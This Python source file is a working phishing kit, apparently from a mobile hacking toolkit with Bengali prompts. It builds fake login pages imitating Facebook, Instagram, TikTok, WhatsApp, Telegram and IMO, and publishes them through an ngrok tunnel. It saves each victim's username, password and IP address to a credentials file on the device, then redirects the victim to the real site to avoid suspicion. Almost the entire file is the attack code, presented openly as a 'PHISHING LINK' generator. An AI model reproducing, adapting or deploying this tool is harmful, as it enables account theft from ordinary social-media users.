import os
import threading
import time
from flask import Flask, request, redirect
from pyngrok import ngrok

GREEN  = "\033[92m"
CYAN   = "\033[96m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BOLD   = "\033[1m"
RESET  = "\033[0m"

CRED_LOG = "/sdcard/FXA-DARK/credentials.txt"
os.makedirs("/sdcard/FXA-DARK", exist_ok=True)

PAGES = {
    "facebook" : {"label":"FACEBOOK",  "color":"#1877F2", "redirect":"https://facebook.com"},
    "instagram": {"label":"INSTAGRAM", "color":"#E1306C", "redirect":"https://instagram.com"},
    "tiktok"   : {"label":"TIKTOK",    "color":"#010101", "redirect":"https://tiktok.com"},
    "whatsapp" : {"label":"WHATSAPP",  "color":"#25D366", "redirect":"https://web.whatsapp.com"},
    "telegram" : {"label":"TELEGRAM",  "color":"#2CA5E0", "redirect":"https://web.telegram.org"},
    "imo"      : {"label":"IMO",       "color":"#0099FF", "redirect":"https://imo.im"},
}

app = Flask(__name__)
cur = "facebook"

def build_page(pl):
    p = PAGES[pl]
    html = """<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>""" + p['label'] + """</title>
<style>
* { margin:0; padding:0; box-sizing:border-box }
body {
    background:#f0f2f5;
    font-family:sans-serif;
    min-height:100vh;
    display:flex;
    align-items:center;
    justify-content:center;
    padding:20px
}
.card {
    background:#fff;
    border-radius:16px;
    padding:36px 32px;
    width:100%;
    max-width:400px;
    text-align:center;
    box-shadow:0 4px 24px rgba(0,0,0,0.12)
}
.brand {
    font-size:1.8rem;
    font-weight:800;
    color:""" + p['color'] + """;
    margin-bottom:8px
}
.sub {
    color:#888;
    font-size:.9rem;
    margin-bottom:28px
}
input {
    width:100%;
    padding:13px 16px;
    border:1.5px solid #ddd;
    border-radius:10px;
    font-size:.95rem;
    margin-bottom:14px;
    outline:none
}
input:focus { border-color:""" + p['color'] + """ }
.btn {
    width:100%;
    padding:13px;
    border:none;
    border-radius:10px;
    background:""" + p['color'] + """;
    color:#fff;
    font-size:1rem;
    font-weight:700;
    cursor:pointer
}
</style>
</head>
<body>
<div class="card">
    <div class="brand">""" + p['label'] + """</div>
    <div class="sub">Log in to your account</div>
    <form method="POST" action="/login">
        <input type="hidden" name="platform" value=\"""" + pl + """\">
        <input type="text" name="username" placeholder="Email or username" required>
        <input type="password" name="password" placeholder="Password" required>
        <button class="btn" type="submit">Log In</button>
    </form>
</div>
</body>
</html>"""
    return html

@app.route("/")
def home():
    return build_page(cur)

@app.route("/login", methods=["POST"])
def login():
    u  = request.form.get("username", "")
    pw = request.form.get("password", "")
    pl = request.form.get("platform", "")
    ip = request.remote_addr
    t  = time.strftime('%Y-%m-%d %H:%M:%S')
    entry = (
        "\n[" + t + "]\n"
        "  Platform : " + pl.upper() + "\n"
        "  Username : " + u + "\n"
        "  Password : " + pw + "\n"
        "  IP       : " + ip + "\n"
        "--------------------------------------------\n"
    )
    with open(CRED_LOG, "a") as f:
        f.write(entry)
    print(GREEN + BOLD + "\n  [★ CREDENTIALS CAPTURED ★]" + RESET)
    print(CYAN + entry + RESET)
    return redirect(PAGES[pl]["redirect"])

def start_phishing(platform):
    global cur
    cur  = platform
    PORT = 9090
    try:
        tunnel = ngrok.connect(PORT, "http")
        url    = tunnel.public_url
    except Exception as e:
        print(RED + "  [!] ngrok error: " + str(e) + RESET)
        print(CYAN + "  Run: ngrok config add-authtoken YOUR_TOKEN" + RESET)
        input("\n  Enter চাপুন...")
        return

    server = threading.Thread(
        target=lambda: app.run(
            host="0.0.0.0",
            port=PORT,
            debug=False,
            use_reloader=False
        ),
        daemon=True
    )
    server.start()
    time.sleep(1)

    print(GREEN + BOLD + """
  ╔══════════════════════════════════════╗
  ║      PHISHING LINK READY             ║
  ╠══════════════════════════════════════╣
  ║  Link : """ + url + """
  ╠══════════════════════════════════════╣
  ║  Credentials saved to:               ║
  ║  """ + CRED_LOG + """
  ╚══════════════════════════════════════╝
""" + RESET)
    print(RED + "  [*] CTRL+C দিয়ে বন্ধ করুন\n" + RESET)

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(GREEN + "\n  [*] বন্ধ হয়েছে।" + RESET)
        ngrok.disconnect(url)

    input("\n  Enter চাপুন...")
